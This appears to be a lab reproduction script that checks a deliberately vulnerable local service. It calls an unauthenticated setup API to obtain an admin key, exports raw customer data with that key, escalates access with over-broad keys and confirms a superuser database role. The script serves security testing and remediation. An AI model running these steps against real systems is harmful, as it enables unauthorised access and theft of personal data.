#!/usr/bin/env bash
# Reproduces the four weak points of the vulnerable `main` configuration.
# Exit code 0 only when every weak point was observed; any other result exits 1.
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-22340}"
DIRECT_PORT="${LAB_DIRECT_PORT:-22341}"
BASE_URL="http://127.0.0.1:${PORT}"
RUN_ID="r$(date +%s)${RANDOM}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-patch-deadline-lab" and d.get("customers_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "jusnity-patch-deadline-lab did not become ready on ${BASE_URL} (another service on this port?)"

# json_get FILE EXPR : evaluate EXPR against the parsed JSON body (d) and print it
json_get() {
  python3 - "$1" "$2" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
print(eval(sys.argv[2], {"d": d}))
PY
}

echo "=== [1] Known vulnerability in the BI component is still unpatched (public entrance) ==="
code="$(curl -sS -o "$TMP_DIR/ver.json" -w '%{http_code}' -m 5 "${BASE_URL}/bi/api/version")"
[[ "$code" == "200" ]] || fail "expected /bi/api/version 200, got ${code}"
[[ "$(json_get "$TMP_DIR/ver.json" 'd["version"]')" == "2.4.0" ]] || fail "expected lab_bi_engine 2.4.0"

code="$(curl -sS -o "$TMP_DIR/setup.json" -w '%{http_code}' -m 5 -X POST -H 'Content-Type: application/json' \
  -d "{\"username\":\"intruder_${RUN_ID}\"}" "${BASE_URL}/bi/api/setup/admin")"
[[ "$code" == "201" ]] || fail "expected unauthenticated setup API to return 201, got ${code}"
intruder_key="$(json_get "$TMP_DIR/setup.json" 'd["api_key"]')"
[[ -n "$intruder_key" ]] || fail "setup API did not return an API key"

code="$(curl -sS -o "$TMP_DIR/dump.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${intruder_key}" "${BASE_URL}/bi/api/datasets/customers")"
[[ "$code" == "200" ]] || fail "expected the self-issued key to export the dataset, got ${code}"
grep -q '山田 太郎' "$TMP_DIR/dump.json" || fail "dataset export did not contain the expected raw name"
grep -q '090-0000-0011' "$TMP_DIR/dump.json" || fail "dataset export did not contain the expected raw phone"
echo "REPRODUCED [1]: unauthenticated setup API issued admin key for intruder_${RUN_ID}; the key exported raw customer data."

echo "=== [2] Advisory intake has no severity deadline and no owner ==="
code="$(curl -sS -o /dev/null -w '%{http_code}' -m 5 -X POST -H 'Content-Type: application/json' \
  -H "Authorization: Bearer demo-key-admin-ops" \
  -d "{\"advisory_id\":\"LAB-ADV-${RUN_ID}\",\"component\":\"lab_bi_engine\",\"affected_below\":\"99.0.0\",\"severity\":\"urgent\",\"published_at\":null}" \
  "${BASE_URL}/ops/advisories")"
[[ "$code" == "201" ]] || fail "expected advisory with unknown severity and no date to be accepted (201), got ${code}"
curl -fsS -m 5 -H "Authorization: Bearer demo-key-admin-ops" "${BASE_URL}/ops/patch-status" > "$TMP_DIR/status.json"
python3 - "$TMP_DIR/status.json" "LAB-ADV-${RUN_ID}" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
items = {x["advisory_id"]: x for x in d.get("items", [])}
known = items.get("LAB-ADV-2026-0007")
new = items.get(sys.argv[2])
if not known or not new:
    sys.exit("FAIL: expected both advisories in patch-status")
if known["affected"] is not True or known["deadline_at"] is not None or known["owner"] is not None:
    sys.exit(f"FAIL: expected LAB-ADV-2026-0007 affected with no deadline/owner, got {known}")
if new["severity"] != "urgent" or new["published_at"] is not None or new["deadline_at"] is not None:
    sys.exit(f"FAIL: expected unvalidated advisory to be stored as-is, got {new}")
print(f"REPRODUCED [2]: LAB-ADV-2026-0007 is affected with deadline_at=None owner=None; "
      f"advisory {sys.argv[2]} with severity 'urgent' and no published_at was accepted.")
PY

echo "=== [3] BI tool is reachable from the public entrance and via a direct backend port ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/bi/api/version" || true)"
printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("engine")=="lab_bi_engine" else 1)' \
  || fail "expected direct backend port ${DIRECT_PORT} to serve lab_bi_engine"
code="$(curl -sS -o /dev/null -w '%{http_code}' -m 5 -H "Authorization: Bearer demo-key-admin-ops" "${BASE_URL}/ops/patch-status")"
[[ "$code" == "200" ]] || fail "expected /ops/patch-status through the public entrance to return 200, got ${code}"
echo "REPRODUCED [3]: /bi/* and /ops/* answer on the public entrance ${PORT}; backend port ${DIRECT_PORT} is published."

echo "=== [4] Leftover ownerless key, over-broad analyst key, raw PII in BI, superuser DB role ==="
code="$(curl -sS -o "$TMP_DIR/tmp_dump.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer demo-key-tmp-sync" "${BASE_URL}/bi/api/datasets/customers")"
[[ "$code" == "200" ]] || fail "expected ownerless key demo-key-tmp-sync to work, got ${code}"
grep -q 'taro.yamada@example.invalid' "$TMP_DIR/tmp_dump.json" || fail "expected raw e-mail in dataset export"
code="$(curl -sS -o /dev/null -w '%{http_code}' -m 5 -X POST -H 'Content-Type: application/json' \
  -H "Authorization: Bearer demo-key-analyst" \
  -d "{\"username\":\"analyst_made_${RUN_ID}\",\"role\":\"admin\"}" "${BASE_URL}/bi/api/admin/accounts")"
[[ "$code" == "201" ]] || fail "expected analyst key to be able to create an admin account, got ${code}"
is_super="$(docker compose exec -T api python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
[[ "$is_super" == "True" ]] || fail "expected lab_bi_app to be SUPERUSER, got '${is_super}'"
echo "REPRODUCED [4]: demo-key-tmp-sync (owner NULL) exported raw PII; analyst key created an admin; DB role is SUPERUSER."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
